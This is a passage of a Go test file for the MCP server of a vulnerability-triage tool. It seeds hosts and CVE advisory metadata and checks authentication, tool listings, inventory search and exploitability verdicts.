package mcp

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/analyzer"
	"github.com/lilfrogdev/vulnfrog/internal/api"
	"github.com/lilfrogdev/vulnfrog/internal/auth"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/logstore"
	"github.com/lilfrogdev/vulnfrog/internal/models"
	"github.com/lilfrogdev/vulnfrog/internal/store"
	"github.com/lilfrogdev/vulnfrog/internal/store/sqlite"
	"github.com/lilfrogdev/vulnfrog/internal/testdb"
	"github.com/lilfrogdev/vulnfrog/internal/wakeups"
)

var mcpTestTemplate = testdb.NewTemplate(func(path string) (io.Closer, error) {
	return sqlite.Open(path)
})

func mcpTestStaticAdvisories() map[string]models.TriageAdvisory {
	return map[string]models.TriageAdvisory{
		"CVE-2024-6387": {
			ID:             "CVE-2024-6387",
			Aliases:        []string{"CVE-2024-6387"},
			Summary:        "OpenSSH regreSSHion: unauthenticated remote code execution in sshd",
			Severity:       models.SeverityCritical,
			CVSSScore:      8.1,
			CVSSVector:     "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H",
			AttackVector:   "network",
			KEV:            false,
			EPSSScore:      0.41,
			EPSSPercentile: 0.97,
			FixedVersions:  []string{"1:9.6p1-3ubuntu13.3"},
			AffectedPackages: []models.AdvisoryAffectedPackage{{
				Name:       "openssh-server",
				Ecosystem:  "Ubuntu",
				Introduced: "4.4p1",
				Fixed:      "1:9.6p1-3ubuntu13.3",
			}},
			Source: "static",
		},
		"CVE-2024-3094": {
			ID:             "CVE-2024-3094",
			Aliases:        []string{"CVE-2024-3094"},
			Summary:        "XZ Utils / liblzma supply chain backdoor",
			Severity:       models.SeverityCritical,
			CVSSScore:      10.0,
			CVSSVector:     "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
			AttackVector:   "network",
			KEV:            true,
			KEVDateAdded:   "2024-03-29",
			EPSSScore:      0.94,
			EPSSPercentile: 0.999,
			FixedVersions:  []string{"5.6.1+really5.4.5-1"},
			AffectedPackages: []models.AdvisoryAffectedPackage{
				{Name: "xz-utils", Ecosystem: "Debian", Introduced: "5.6.0", Fixed: "5.6.1+really5.4.5-1"},
				{Name: "liblzma5", Ecosystem: "Debian", Introduced: "5.6.0", Fixed: "5.6.1+really5.4.5-1"},
				{Name: "xz-utils", Ecosystem: "Ubuntu", Introduced: "5.6.0", Fixed: "5.6.1+really5.4.5-1"},
				{Name: "liblzma5", Ecosystem: "Ubuntu", Introduced: "5.6.0", Fixed: "5.6.1+really5.4.5-1"},
			},
			Source: "static",
		},
	}
}

func newTestServer(t *testing.T) (*Server, store.Store, *auth.LocalAdminAuth) {
	t.Helper()
	return newTestServerWithLogStore(t, nil)
}

func newTestServerWithLogStore(t *testing.T, ls logstore.LogStore) (*Server, store.Store, *auth.LocalAdminAuth) {
	t.Helper()
	st := testdb.OpenMemory(t, mcpTestTemplate, sqlite.Open)
	a := auth.NewLocalAdminAuth(st, "test-session-secret", false)
	s := NewServer(Options{
		Store: st,
		Auth:  a,
		Triage: analyzer.NewTriageEngine(analyzer.TriageOptions{
			StaticAdvisories: mcpTestStaticAdvisories(),
			OfflineOnly:      true,
		}),
		BaseURL:  "https://vulnfrog.test",
		LogStore: ls,
	})
	return s, st, a
}

func createKey(t *testing.T, a *auth.LocalAdminAuth, name string, scopes ...string) string {
	t.Helper()
	_, raw, err := a.CreateAPIKey(context.Background(), models.DefaultWorkspaceID, name, scopes, nil)
	if err != nil {
		t.Fatalf("create api key: %v", err)
	}
	return raw
}

func seedHost(t *testing.T, st store.Store) (models.Host, models.Finding) {
	t.Helper()
	ctx := context.Background()
	workspaceID := models.DefaultWorkspaceID
	now := time.Now().UTC().Truncate(time.Second)

	host := models.Host{
		ID:              "hst_test",
		WorkspaceID:     workspaceID,
		Hostname:        "web-1",
		Status:          models.HostStatusOnline,
		LastHeartbeatAt: now,
		CreatedAt:       now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("seed host: %v", err)
	}

	previous := models.Snapshot{
		ID:          "snap_previous",
		WorkspaceID: workspaceID,
		HostID:      host.ID,
		CollectedAt: now.Add(-time.Hour),
		Facts:       models.SnapshotFacts{Host: models.HostMetadata{Hostname: host.Hostname}},
	}
	latest := models.Snapshot{
		ID:          "snap_latest",
		WorkspaceID: workspaceID,
		HostID:      host.ID,
		CollectedAt: now,
		Facts: models.SnapshotFacts{
			Host: models.HostMetadata{Hostname: host.Hostname, OS: "linux", Distro: "Ubuntu", DistroVersion: "24.04"},
			Ports: []models.ListeningSocket{{
				Protocol: "tcp", BindAddress: "0.0.0.0", Port: 6379, Process: "redis-server", User: "redis", Public: true,
			}},
			Firewall: models.FirewallPosture{Backend: "ufw", Active: false, DefaultInbound: "allow"},
			Packages: []models.PackageInfo{
				{Name: "openssh-server", Version: "1:9.6p1-3ubuntu13.2", Ecosystem: "Ubuntu", Manager: "dpkg"},
				{Name: "redis-server", Version: "7:7.0.15-1", Ecosystem: "Ubuntu", Manager: "dpkg"},
			},
			Processes: []models.ProcessInfo{
				{PID: 100, PPID: 1, User: "root", Comm: "sshd", Args: "/usr/sbin/sshd -D"},
				{PID: 200, PPID: 1, User: "redis", Comm: "redis-server", Args: "/usr/bin/redis-server 0.0.0.0:6379"},
			},
			Services: []models.ServiceInfo{
				{Unit: "ssh.service", ActiveState: "active", Process: "sshd", User: "root"},
				{Unit: "redis-server.service", ActiveState: "active", Process: "redis-server", User: "redis"},
			},
			Docker: models.DockerPosture{Available: true, Containers: []models.DockerContainer{{
				ID: "ctr_web", Name: "web", Image: "nginx:1.25", State: "running",
				Ports: []models.DockerPortBinding{{HostIP: "127.0.0.1", HostPort: 8081, ContainerPort: 80, Protocol: "tcp"}},
			}}},
			ContainerPackages: []models.ContainerPackageInfo{{
				ContainerID: "ctr_web", ContainerName: "web", Image: "nginx:1.25",
				Name: "openssl", Version: "3.0.12", Ecosystem: "Alpine", Manager: "apk",
			}},
		},
	}
	for _, snap := range []models.Snapshot{previous, latest} {
		if err := st.CreateSnapshot(ctx, snap); err != nil {
			t.Fatalf("seed snapshot: %v", err)
		}
	}

	findings, err := st.ReplaceHostFindings(ctx, workspaceID, host.ID, []models.Finding{{
		ID:          "fnd_test",
		Fingerprint: "fp-test",
		RuleID:      analyzer.RuleExposureSensitive,
		Category:    models.CategoryExposure,
		Severity:    models.SeverityCritical,
		Status:      models.FindingStatusOpen,
		Title:       "Redis exposed",
		Description: "Redis is publicly exposed.",
		Remediation: "Bind Redis to localhost.",
		Port:        6379,
		Service:     "redis-server",
	}}, now)
	if err != nil {
		t.Fatalf("seed findings: %v", err)
	}
	finding := findings[0]

	if err := st.CreateDriftEvents(ctx, []models.DriftEvent{{
		ID:          "drift_test",
		WorkspaceID: workspaceID,
		HostID:      host.ID,
		Hostname:    host.Hostname,
		Kind:        "port_opened",
		Severity:    models.SeverityHigh,
		Title:       "Port 6379 opened",
		Detail:      "A new public listener appeared.",
		CreatedAt:   now,
	}}); err != nil {
		t.Fatalf("seed drift: %v", err)
	}

	counts := analyzer.CountOpenFindings(findings)
	host.LatestSnapshotID = latest.ID
	host.LastSnapshotAt = &latest.CollectedAt
	host.FindingCounts = counts
	host.PostureScore = analyzer.ComputePostureScore(findings)
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("update seeded host: %v", err)
	}
	return host, finding
}

type rpcEnvelope struct {
	JSONRPC string          `json:"jsonrpc"`
	ID      any             `json:"id"`
	Result  json.RawMessage `json:"result"`
	Error   *rpcErrorBody   `json:"error"`
}

type rpcErrorBody struct {
	Code    int    `json:"code"`
	Message string `json:"message"`
}

func do(t *testing.T, s *Server, method, token string, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(method, "/mcp", bytes.NewReader(body))
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, req)
	return rec
}

func rpc(t *testing.T, s *Server, token, method string, params any) *httptest.ResponseRecorder {
	t.Helper()
	payload := map[string]any{"jsonrpc": "2.0", "id": 1, "method": method}
	if params != nil {
		payload["params"] = params
	}
	body, err := json.Marshal(payload)
	if err != nil {
		t.Fatalf("marshal rpc request: %v", err)
	}
	return do(t, s, http.MethodPost, token, body)
}

func decodeEnvelope(t *testing.T, rec *httptest.ResponseRecorder) rpcEnvelope {
	t.Helper()
	var env rpcEnvelope
	if err := json.Unmarshal(rec.Body.Bytes(), &env); err != nil {
		t.Fatalf("decode rpc response %q: %v", rec.Body.String(), err)
	}
	return env
}

func callTool(t *testing.T, s *Server, token, name string, args any) (map[string]any, string, bool) {
	t.Helper()
	rec := rpc(t, s, token, "tools/call", map[string]any{"name": name, "arguments": args})
	return parseToolCall(t, rec, name)
}

func callToolWithContext(t *testing.T, ctx context.Context, s *Server, token, name string, args any) (map[string]any, string, bool) {
	t.Helper()
	body, err := json.Marshal(map[string]any{
		"jsonrpc": "2.0",
		"id":      1,
		"method":  "tools/call",
		"params":  map[string]any{"name": name, "arguments": args},
	})
	if err != nil {
		t.Fatalf("marshal tools/call: %v", err)
	}
	req := httptest.NewRequest(http.MethodPost, "/mcp", bytes.NewReader(body)).WithContext(ctx)
	req.Header.Set("Authorization", "Bearer "+token)
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, req)
	return parseToolCall(t, rec, name)
}

func callToolWithSession(t *testing.T, s *Server, sessionToken, name string, args any) (map[string]any, string, bool) {
	t.Helper()
	body, err := json.Marshal(map[string]any{
		"jsonrpc": "2.0",
		"id":      1,
		"method":  "tools/call",
		"params":  map[string]any{"name": name, "arguments": args},
	})
	if err != nil {
		t.Fatalf("marshal tools/call: %v", err)
	}
	rec := mcpRequestWithCookie(t, s, sessionToken, body)
	return parseToolCall(t, rec, name)
}

func mcpRequestWithCookie(t *testing.T, s *Server, sessionToken string, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodPost, "/mcp", bytes.NewReader(body))
	req.Header.Set("Cookie", auth.SessionCookieName+"="+sessionToken)
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	s.ServeHTTP(rec, req)
	return rec
}

func parseToolCall(t *testing.T, rec *httptest.ResponseRecorder, name string) (map[string]any, string, bool) {
	t.Helper()
	if rec.Code != http.StatusOK {
		t.Fatalf("tools/call %s status = %d, body %s", name, rec.Code, rec.Body.String())
	}
	env := decodeEnvelope(t, rec)
	if env.Error != nil {
		t.Fatalf("tools/call %s rpc error: %+v", name, env.Error)
	}

	var out struct {
		Content []struct {
			Type string `json:"type"`
			Text string `json:"text"`
		} `json:"content"`
		IsError bool `json:"isError"`
	}
	if err := json.Unmarshal(env.Result, &out); err != nil {
		t.Fatalf("decode tool result: %v", err)
	}
	if len(out.Content) != 1 || out.Content[0].Type != "text" {
		t.Fatalf("tools/call %s returned unexpected content: %+v", name, out.Content)
	}
	text := out.Content[0].Text
	if out.IsError {
		return nil, text, true
	}
	var decoded map[string]any
	if err := json.Unmarshal([]byte(text), &decoded); err != nil {
		t.Fatalf("decode tool text for %s: %v\n%s", name, err, text)
	}
	return decoded, text, false
}

func asMap(t *testing.T, value any) map[string]any {
	t.Helper()
	m, ok := value.(map[string]any)
	if !ok {
		t.Fatalf("expected object, got %T", value)
	}
	return m
}

func asSlice(t *testing.T, value any) []any {
	t.Helper()
	s, ok := value.([]any)
	if !ok {
		t.Fatalf("expected array, got %T", value)
	}
	return s
}

func TestRejectsUnauthenticatedAndAgentTokens(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)

	if rec := rpc(t, s, "", "initialize", nil); rec.Code != http.StatusUnauthorized {
		t.Fatalf("unauthenticated status = %d, want %d", rec.Code, http.StatusUnauthorized)
	}

	rawAgent := "agent-raw-token"
	now := time.Now().UTC()
	if err := st.UpsertHost(context.Background(), models.Host{
		ID:             "hst_agent",
		WorkspaceID:    models.DefaultWorkspaceID,
		Hostname:       "agent-host",
		AgentTokenHash: a.HashToken(rawAgent),
		Status:         models.HostStatusOnline,
		CreatedAt:      now,
	}); err != nil {
		t.Fatalf("seed agent host: %v", err)
	}
	if rec := rpc(t, s, rawAgent, "initialize", nil); rec.Code != http.StatusUnauthorized {
		t.Fatalf("agent token status = %d, want %d", rec.Code, http.StatusUnauthorized)
	}
}

func TestInitializeAndToolsList(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "read", auth.ScopeRead)

	rec := rpc(t, s, token, "initialize", nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("initialize status = %d, body %s", rec.Code, rec.Body.String())
	}
	env := decodeEnvelope(t, rec)
	if env.Error != nil {
		t.Fatalf("initialize error: %+v", env.Error)
	}
	var init struct {
		ProtocolVersion string `json:"protocolVersion"`
		Capabilities    struct {
			Tools struct {
				ListChanged bool `json:"listChanged"`
			} `json:"tools"`
			Prompts map[string]any `json:"prompts"`
		} `json:"capabilities"`
		ServerInfo struct {
			Name    string `json:"name"`
			Version string `json:"version"`
		} `json:"serverInfo"`
	}
	if err := json.Unmarshal(env.Result, &init); err != nil {
		t.Fatalf("decode initialize: %v", err)
	}
	if init.ProtocolVersion != "2025-03-26" {
		t.Errorf("protocolVersion = %q", init.ProtocolVersion)
	}
	if init.Capabilities.Tools.ListChanged {
		t.Error("tools.listChanged = true, want false")
	}
	if init.Capabilities.Prompts == nil {
		t.Error("capabilities.prompts is missing")
	}
	if init.ServerInfo.Name != "vulnfrog" {
		t.Errorf("serverInfo.name = %q", init.ServerInfo.Name)
	}

	rec = rpc(t, s, token, "tools/list", nil)
	if rec.Code != http.StatusOK {
		t.Fatalf("tools/list status = %d, body %s", rec.Code, rec.Body.String())
	}
	env = decodeEnvelope(t, rec)
	if env.Error != nil {
		t.Fatalf("tools/list error: %+v", env.Error)
	}
	var listing struct {
		Tools []struct {
			Name        string         `json:"name"`
			Description string         `json:"description"`
			InputSchema map[string]any `json:"inputSchema"`
		} `json:"tools"`
	}
	if err := json.Unmarshal(env.Result, &listing); err != nil {
		t.Fatalf("decode tools/list: %v", err)
	}

	want := map[string]bool{
		"list_hosts":                true,
		"get_host_detail":           true,
		"get_attack_surface":        true,
		"get_attack_paths":          true,
		"explain_host_risk":         true,
		"search_inventory":          true,
		"assess_cve":                true,
		"list_findings":             true,
		"get_host_drift":            true,
		"create_enrollment_token":   true,
		"get_agent_install_command": true,
		"set_host_tags":             true,
		"get_fleet_overview":        true,
		"suppress_finding":          true,
		"unsuppress_finding":        true,
		"list_alert_channels":       true,
		"upsert_alert_channel":      true,
		"get_policy":                true,
		"update_policy":             true,
		"get_compliance_summary":    true,
		"get_crypto_posture":        true,
		"export_poam":               true,
		"query_security_logs":       true,
		"query_audit_log":           true,
		"verify_audit_log":          true,
		"get_fim_status":            true,
		"get_runtime_summary":       true,
		"query_runtime_events":      true,
		"list_pending_pairings":     true,
		"approve_pairing":           true,
		"reject_pairing":            true,
		"list_wakeups":              true,
		"upsert_wakeup":             true,
		"delete_wakeup":             true,
		"test_wakeup":               true,
		"list_workspaces":           true,
		"list_roles":                true,
		"list_members":              true,
	}
	if len(listing.Tools) != len(want) {
		t.Fatalf("tool count = %d, want %d", len(listing.Tools), len(want))
	}
	for _, tool := range listing.Tools {
		if !want[tool.Name] {
			t.Errorf("unexpected tool %q", tool.Name)
		}
		if tool.Description == "" {
			t.Errorf("tool %q has empty description", tool.Name)
		}
		if tool.InputSchema["type"] != "object" {
			t.Errorf("tool %q inputSchema.type = %v", tool.Name, tool.InputSchema["type"])
		}
		properties, _ := tool.InputSchema["properties"].(map[string]any)
		_, hasWorkspace := properties["workspace"]
		if tool.Name == "list_workspaces" && hasWorkspace {
			t.Errorf("list_workspaces must not accept a workspace argument")
		}
		if tool.Name != "list_workspaces" && !hasWorkspace {
			t.Errorf("tool %q is missing the optional workspace property", tool.Name)
		}
		delete(want, tool.Name)
	}
	if len(want) != 0 {
		t.Errorf("missing tools: %v", want)
	}
}

func TestReadTools(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	token := createKey(t, a, "read", auth.ScopeRead)

	result, text, isErr := callTool(t, s, token, "list_hosts", map[string]any{})
	if isErr {
		t.Fatalf("list_hosts error: %s", text)
	}
	hosts := asSlice(t, result["hosts"])
	if len(hosts) != 1 {
		t.Fatalf("list_hosts count = %d, want 1", len(hosts))
	}
	if got := asMap(t, hosts[0])["id"]; got != host.ID {
		t.Errorf("list_hosts host id = %v, want %s", got, host.ID)
	}

	result, text, isErr = callTool(t, s, token, "get_host_detail", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("get_host_detail error: %s", text)
	}
	if got := asMap(t, result["host"])["id"]; got != host.ID {
		t.Errorf("detail host id = %v, want %s", got, host.ID)
	}
	if got := asMap(t, result["latest_snapshot"])["id"]; got != "snap_latest" {
		t.Errorf("latest snapshot id = %v", got)
	}
	if got := asMap(t, result["previous_snapshot"])["id"]; got != "snap_previous" {
		t.Errorf("previous snapshot id = %v", got)
	}
	if len(asSlice(t, result["findings"])) != 1 {
		t.Errorf("detail findings count = %d, want 1", len(asSlice(t, result["findings"])))
	}
	if len(asSlice(t, result["attack_surface"])) == 0 {
		t.Error("detail attack_surface is empty")
	}
	if len(asSlice(t, result["drift"])) != 1 {
		t.Errorf("detail drift count = %d, want 1", len(asSlice(t, result["drift"])))
	}

	result, text, isErr = callTool(t, s, token, "get_attack_surface", map[string]any{
		"host_id":  host.ID,
		"severity": "critical",
		"query":    "redis",
	})
	if isErr {
		t.Fatalf("get_attack_surface error: %s", text)
	}
	if entries := asSlice(t, result["entries"]); len(entries) != 1 {
		t.Errorf("attack surface entries = %d, want 1", len(entries))
	}

	result, text, isErr = callTool(t, s, token, "list_findings", map[string]any{
		"host_id":  host.ID,
		"severity": "critical",
		"status":   "open",
		"category": "exposure",
		"query":    "redis",
		"limit":    10,
	})
	if isErr {
		t.Fatalf("list_findings error: %s", text)
	}
	if findings := asSlice(t, result["findings"]); len(findings) != 1 {
		t.Errorf("list_findings count = %d, want 1", len(findings))
	}

	result, text, isErr = callTool(t, s, token, "get_host_drift", map[string]any{"host_id": host.ID, "limit": 10})
	if isErr {
		t.Fatalf("get_host_drift error: %s", text)
	}
	if drift := asSlice(t, result["drift"]); len(drift) != 1 {
		t.Errorf("drift count = %d, want 1", len(drift))
	}

	_, text, isErr = callTool(t, s, token, "get_host_drift", map[string]any{"host_id": "hst_missing"})
	if !isErr {
		t.Fatal("get_host_drift for a missing host succeeded")
	}
	if !strings.Contains(text, "not found") {
		t.Errorf("get_host_drift missing host error = %q", text)
	}

	result, text, isErr = callTool(t, s, token, "list_alert_channels", map[string]any{})
	if isErr {
		t.Fatalf("list_alert_channels error: %s", text)
	}
	if channels := asSlice(t, result["channels"]); len(channels) != 0 {
		t.Errorf("alert channel count = %d, want 0", len(channels))
	}

	result, text, isErr = callTool(t, s, token, "get_policy", map[string]any{})
	if isErr {
		t.Fatalf("get_policy error: %s", text)
	}
	if got := asMap(t, result["policy"])["min_alert_severity"]; got != "high" {
		t.Errorf("policy min_alert_severity = %v, want high", got)
	}
}

func seedPublicHost(t *testing.T, st store.Store) models.Host {
	t.Helper()
	ctx := context.Background()
	workspaceID := models.DefaultWorkspaceID
	now := time.Now().UTC().Truncate(time.Second)

	host := models.Host{
		ID:              "hst_public",
		WorkspaceID:     workspaceID,
		Hostname:        "edge-1",
		Distro:          "Ubuntu",
		Status:          models.HostStatusOnline,
		LastHeartbeatAt: now,
		CreatedAt:       now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("seed public host: %v", err)
	}

	snap := models.Snapshot{
		ID:          "snap_public",
		WorkspaceID: workspaceID,
		HostID:      host.ID,
		CollectedAt: now,
		Facts: models.SnapshotFacts{
			Host: models.HostMetadata{Hostname: host.Hostname, OS: "linux", Distro: "Ubuntu"},
			Ports: []models.ListeningSocket{{
				Protocol: "tcp", BindAddress: "0.0.0.0", Port: 22, Process: "sshd", User: "root", Public: true,
			}},
			Firewall: models.FirewallPosture{Backend: "ufw", Active: false, DefaultInbound: "allow"},
			SSH:      models.SSHConfig{Present: true, Port: 22, PermitRootLogin: "yes", PasswordAuthentication: "yes"},
			Packages: []models.PackageInfo{
				{Name: "openssh-server", Version: "1:9.6p1-3ubuntu13.2", Ecosystem: "Ubuntu", Manager: "dpkg"},
			},
			Processes: []models.ProcessInfo{
				{PID: 300, PPID: 1, User: "root", Comm: "sshd", Args: "/usr/sbin/sshd -D"},
			},
			Services: []models.ServiceInfo{
				{Unit: "ssh.service", ActiveState: "active", Process: "sshd", User: "root"},
			},
		},
	}
	if err := st.CreateSnapshot(ctx, snap); err != nil {
		t.Fatalf("seed public snapshot: %v", err)
	}
	host.LatestSnapshotID = snap.ID
	host.LastSnapshotAt = &snap.CollectedAt
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("update public host: %v", err)
	}
	return host
}

func containsValue(values []string, want string) bool {
	for _, value := range values {
		if value == want {
			return true
		}
	}
	return false
}

func asStrings(t *testing.T, value any) []string {
	t.Helper()
	raw := asSlice(t, value)
	out := make([]string, 0, len(raw))
	for _, entry := range raw {
		s, ok := entry.(string)
		if !ok {
			t.Fatalf("expected string, got %T", entry)
		}
		out = append(out, s)
	}
	return out
}

func TestSearchInventory(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	token := createKey(t, a, "read", auth.ScopeRead)

	result, text, isErr := callTool(t, s, token, "search_inventory", map[string]any{})
	if isErr {
		t.Fatalf("search_inventory packages error: %s", text)
	}
	if result["type"] != "packages" {
		t.Fatalf("default type = %v, want packages", result["type"])
	}
	if total := result["total"].(float64); total != 3 {
		t.Errorf("package total = %v, want 3", total)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{
		"type":  "packages",
		"query": "OPENSSL",
	})
	if isErr {
		t.Fatalf("search_inventory package query error: %s", text)
	}
	items := asSlice(t, result["items"])
	if len(items) != 1 {
		t.Fatalf("openssl package count = %d, want 1", len(items))
	}
	openssl := asMap(t, items[0])
	if openssl["name"] != "openssl" || openssl["source"] != "container" || openssl["container_name"] != "web" {
		t.Errorf("openssl package = %+v", openssl)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{
		"type":  "packages",
		"limit": 1,
	})
	if isErr {
		t.Fatalf("search_inventory limited error: %s", text)
	}
	if items := asSlice(t, result["items"]); len(items) != 1 {
		t.Fatalf("limited package count = %d, want 1", len(items))
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{"type": "containers"})
	if isErr {
		t.Fatalf("search_inventory containers error: %s", text)
	}
	if total := result["total"].(float64); total != 1 {
		t.Errorf("container total = %v, want 1", total)
	}
	container := asMap(t, asSlice(t, result["items"])[0])
	if container["name"] != "web" || container["image"] != "nginx:1.25" || container["public"] != false {
		t.Errorf("container = %+v", container)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{
		"type":        "containers",
		"query":       "nginx",
		"public_only": true,
	})
	if isErr {
		t.Fatalf("search_inventory public containers error: %s", text)
	}
	if total := result["total"].(float64); total != 0 {
		t.Errorf("public container total = %v, want 0", total)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{"type": "services"})
	if isErr {
		t.Fatalf("search_inventory services error: %s", text)
	}
	if total := result["total"].(float64); total != 2 {
		t.Errorf("service total = %v, want 2", total)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{
		"type":        "services",
		"query":       "redis",
		"public_only": true,
		"host_id":     host.ID,
	})
	if isErr {
		t.Fatalf("search_inventory public services error: %s", text)
	}
	services := asSlice(t, result["items"])
	if len(services) != 1 {
		t.Fatalf("public redis service count = %d, want 1", len(services))
	}
	if svc := asMap(t, services[0]); svc["unit_name"] != "redis-server.service" || svc["public"] != true {
		t.Errorf("redis service = %+v", svc)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{"type": "processes"})
	if isErr {
		t.Fatalf("search_inventory processes error: %s", text)
	}
	if total := result["total"].(float64); total != 2 {
		t.Errorf("process total = %v, want 2", total)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{
		"type":  "processes",
		"query": "redis",
	})
	if isErr {
		t.Fatalf("search_inventory process query error: %s", text)
	}
	procs := asSlice(t, result["items"])
	if len(procs) != 1 {
		t.Fatalf("redis process count = %d, want 1", len(procs))
	}
	proc := asMap(t, procs[0])
	if proc["host_id"] != host.ID || proc["hostname"] != "web-1" || proc["comm"] != "redis-server" ||
		proc["pid"] != float64(200) || proc["ppid"] != float64(1) || proc["user"] != "redis" {
		t.Errorf("redis process = %+v", proc)
	}
	if args, _ := proc["args"].(string); !strings.Contains(args, "6379") {
		t.Errorf("redis process args = %q", args)
	}

	if _, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{
		"type":    "processes",
		"host_id": "hst_missing",
	}); !isErr || !strings.Contains(text, "not found") {
		t.Errorf("missing host error = %q isError = %v", text, isErr)
	}

	if _, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{"type": "bogus"}); !isErr || !strings.Contains(text, "invalid type") {
		t.Errorf("invalid type error = %q isError = %v", text, isErr)
	}

	ctx := context.Background()
	now := time.Now().UTC()
	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_other", Name: "Other", CreatedAt: now}); err != nil {
		t.Fatalf("seed other workspace: %v", err)
	}
	if err := st.UpsertHost(ctx, models.Host{
		ID: "hst_other", WorkspaceID: "ws_other", Hostname: "other-1", Status: models.HostStatusOnline, CreatedAt: now,
	}); err != nil {
		t.Fatalf("seed other host: %v", err)
	}
	if err := st.CreateSnapshot(ctx, models.Snapshot{
		ID: "snap_other", WorkspaceID: "ws_other", HostID: "hst_other", CollectedAt: now,
		Facts: models.SnapshotFacts{
			Host:     models.HostMetadata{Hostname: "other-1"},
			Packages: []models.PackageInfo{{Name: "openssl", Version: "9.9", Ecosystem: "Ubuntu", Manager: "dpkg"}},
		},
	}); err != nil {
		t.Fatalf("seed other snapshot: %v", err)
	}

	result, text, isErr = callTool(t, s, token, "search_inventory", map[string]any{
		"type":  "packages",
		"query": "openssl",
	})
	if isErr {
		t.Fatalf("search_inventory isolation error: %s", text)
	}
	if total := result["total"].(float64); total != 1 {
		t.Errorf("workspace-isolated openssl total = %v, want 1", total)
	}
}

func TestAssessCVE(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	public := seedPublicHost(t, st)
	token := createKey(t, a, "read", auth.ScopeRead)

	result, text, isErr := callTool(t, s, token, "assess_cve", map[string]any{"cve_id": "CVE-2024-6387"})
	if isErr {
		t.Fatalf("assess_cve error: %s", text)
	}
	if result["mode"] != "cve" {
		t.Errorf("mode = %v, want cve", result["mode"])
	}
	advisory := asMap(t, result["advisory"])
	if advisory["id"] != "CVE-2024-6387" {
		t.Errorf("advisory id = %v", advisory["id"])
	}
	hosts := asSlice(t, result["hosts"])
	if len(hosts) != 2 {
		t.Fatalf("triage host count = %d, want 2", len(hosts))
	}
	summary := asMap(t, result["summary"])
	if summary["total_hosts"] != float64(2) || summary["exploitable_now"] != float64(1) ||
		summary["internal_only"] != float64(1) || summary["present_mitigated"] != float64(0) ||
		summary["not_affected"] != float64(0) {
		t.Errorf("summary = %+v", summary)
	}

	byHost := map[string]map[string]any{}
	for _, entry := range hosts {
		m := asMap(t, entry)
		byHost[m["host_id"].(string)] = m
	}

	publicResult := byHost[public.ID]
	if publicResult["verdict"] != "exploitable_now" {
		t.Errorf("public verdict = %v, want exploitable_now", publicResult["verdict"])
	}
	amplifiers := asStrings(t, publicResult["amplifiers"])
	if !containsValue(amplifiers, "public_unblocked") || !containsValue(amplifiers, "high_epss") {
		t.Errorf("public amplifiers = %v", amplifiers)
	}
	if reasons := asStrings(t, publicResult["reasons"]); len(reasons) == 0 {
		t.Error("public reasons are empty")
	}
	if remediation, _ := publicResult["remediation"].(string); !strings.Contains(remediation, "apt-get") {
		t.Errorf("public remediation = %q", remediation)
	}
	if len(asSlice(t, publicResult["matched_assets"])) == 0 {
		t.Error("public matched_assets are empty")
	}

	internal := byHost[host.ID]
	if internal["verdict"] != "internal_only" {
		t.Errorf("internal verdict = %v, want internal_only", internal["verdict"])
	}
	if reasons := asStrings(t, internal["reasons"]); len(reasons) == 0 {
		t.Error("internal reasons are empty")
	}

	result, text, isErr = callTool(t, s, token, "assess_cve", map[string]any{
		"package":    "openssl",
		"version_lt": "3.0.13",
	})
	if isErr {
		t.Fatalf("assess_cve zero-day error: %s", text)
	}
	if result["mode"] != "zero_day" {
		t.Errorf("zero-day mode = %v, want zero_day", result["mode"])
	}
	zeroAdvisory := asMap(t, result["advisory"])
	if zeroAdvisory["id"] != "zero_day" {
		t.Errorf("zero-day advisory id = %v", zeroAdvisory["id"])
	}
	var containerPackageSeen bool
	for _, entry := range asSlice(t, result["hosts"]) {
		m := asMap(t, entry)
		if m["host_id"] != host.ID {
			continue
		}
		if m["verdict"] != "internal_only" {
			t.Errorf("zero-day verdict = %v, want internal_only", m["verdict"])
		}
		for _, asset := range asSlice(t, m["matched_assets"]) {
			if asMap(t, asset)["kind"] == "container_package" {
				containerPackageSeen = true
			}
		}
		if remediation, _ := m["remediation"].(string); remediation == "" {
			t.Error("zero-day remediation is empty")
		}
	}
